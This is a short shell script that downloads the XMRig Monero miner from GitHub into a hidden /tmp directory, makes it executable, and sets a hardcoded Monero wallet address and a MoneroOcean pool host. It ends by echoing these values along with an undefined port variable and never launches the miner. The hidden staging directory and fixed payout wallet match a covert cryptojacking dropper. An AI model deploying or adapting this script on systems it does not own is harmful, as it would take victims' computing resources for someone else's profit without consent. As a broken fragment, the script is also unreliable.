#!/bin/sh
D=/tmp/.miner-cache
mkdir -p "$D"
curl -fsSL "https://github.com/xmrig/xmrig/releases/download/v6.22.0/xmrig-6.22.0-linux-static-x64.tar.gz" -o "$D/x.tgz"
tar xzf "$D/x.tgz" -C "$D"
chmod +x "$D/xmrig"
W=44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A
H=gulf.moneroocean.stream
echo "$W $H:$P"
